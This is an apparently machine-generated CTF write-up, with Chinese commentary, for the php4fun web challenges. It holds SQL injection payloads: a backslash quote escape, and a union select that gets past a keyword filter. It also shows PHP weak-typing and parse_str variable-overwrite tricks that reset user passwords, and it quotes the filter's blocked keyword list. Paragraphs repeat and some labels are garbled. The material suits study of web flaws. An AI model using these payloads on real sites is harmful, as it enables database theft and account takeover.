# php4fun

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC31AD4D7BF7679C`
> Repository: imagemlt/CTF_web_dockers
> Original path: php4fun/README.md
> Source: https://github.com/imagemlt/CTF_web_dockers/blob/55cf0bbd3e5f101993f851f333251fcaff5e3bfd/php4fun/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF Web Dockers
**Difficulty:** 

## Description

htmlentities()转义了单引号和双引号，但是忽略了反斜线，所以可以用\将原SQL语句中的第二个单引号转义，成功逃逸引号。 payload:http://foobar/challenge1.php?username=\&password=<REDACTED_SECRET>

## Concept

htmlentities()转义了单引号和双引号，但是忽略了反斜线，所以可以用\将原SQL语句中的第二个单引号转义，成功逃逸引号。 payload:http://foobar/challenge1.php?username=\&password=<REDACTED_SECRET>

## Objective

Reproduce the documented solution for php4fun and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- challenge5:
- challenge9:
- challenge9: (command 2)
- challenge9: (command 3)

## Phases

### analysis: challenge5:

PHP弱类型导致的BUG，当$var是一个字符串/数组的时候，访问$var["any string"]跟访问$var[intval("any string")]效果是一样的，所以就有如下思路: 1. 访问http://foobar/challenge5.php?userInfo=a:2:{s:2:"id";s:1:"8";s:4:"pass";s:12:"MAYBECHANGED";}&newPass=8将账号jimbo18714的密码修改为8 2. 访问http://foobar/challenge5.php?userInfo=s:1:"8";&newPass=1将ID为1的账号密码修改为1 开始对2很迷,不知道为啥修改了id=1的用户的密码,而不是修改了id=8的,最后@yichin大牛指点之后才明白:

```php
if($oldPass == $userInfo['pass']){
    $userInfo['pass'] = $newPass; //这里修改了$userInfo,改成了 1  
    $query = 'UPDATE users SET pass = \''.mres($newPass).'\' WHERE id = \''.mres($userInfo['id']).'\';';
    mysql_query($query);
    echo 'Password Changed.';
}
```

### analysis: challenge9:

漏洞挺明显的,主要是40行parse_str($_SERVER['QUERY_STRING']) 导致的变量覆盖漏洞.既然存在变量覆盖漏洞,那就想办法找到在 parse_str($_SERVER['QUERY_STRING'])这句代码之前出现初始化的有用变量 或者是在parse_str($_SERVER['QUERY_STRING'])之后出现的未初始化变量. 看到第50-52行: 所以 $query_parts可控,可以直接导入sql语句造成注入. 但是却有过滤 最后的payload为:

```php
if($col) {
        $query_parts = $col . " like '%" . $keyword . "%'";
    }
```

### analysis: challenge9: (command 2)

漏洞挺明显的,主要是40行parse_str($_SERVER['QUERY_STRING']) 导致的变量覆盖漏洞.既然存在变量覆盖漏洞,那就想办法找到在 parse_str($_SERVER['QUERY_STRING'])这句代码之前出现初始化的有用变量 或者是在parse_str($_SERVER['QUERY_STRING'])之后出现的未初始化变量. 看到第50-52行: 所以 $query_parts可控,可以直接导入sql语句造成注入. 但是却有过滤 最后的payload为:

```php
function nojam_firewall(){
    $INFO = parse_url($_SERVER['REQUEST_URI']);
    parse_str($INFO['query'], $query);
    $filter = ["union", "select", "information_schema", "from"];
    foreach($query as $q){
        foreach($filter as $f){
            if (preg_match("/".$f."/i", $q)){
                nojam_log($INFO);
                die("attack detected!");
            }
        }
    }
}
```

### analysis: challenge9: (command 3)

漏洞挺明显的,主要是40行parse_str($_SERVER['QUERY_STRING']) 导致的变量覆盖漏洞.既然存在变量覆盖漏洞,那就想办法找到在 parse_str($_SERVER['QUERY_STRING'])这句代码之前出现初始化的有用变量 或者是在parse_str($_SERVER['QUERY_STRING'])之后出现的未初始化变量. 看到第50-52行: 所以 $query_parts可控,可以直接导入sql语句造成注入. 但是却有过滤 最后的payload为:

```bash
///index.php?search_cols=a|b&keyword=xxxx&operator=and&query_parts=123 union select 1,2,3,flag from flag
```

## Source

- Repository: `imagemlt/CTF_web_dockers`
- Path: `php4fun/README.md`
- Commit: `55cf0bbd3e5f101993f851f333251fcaff5e3bfd`
- URL: https://github.com/imagemlt/CTF_web_dockers/blob/55cf0bbd3e5f101993f851f333251fcaff5e3bfd/php4fun/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
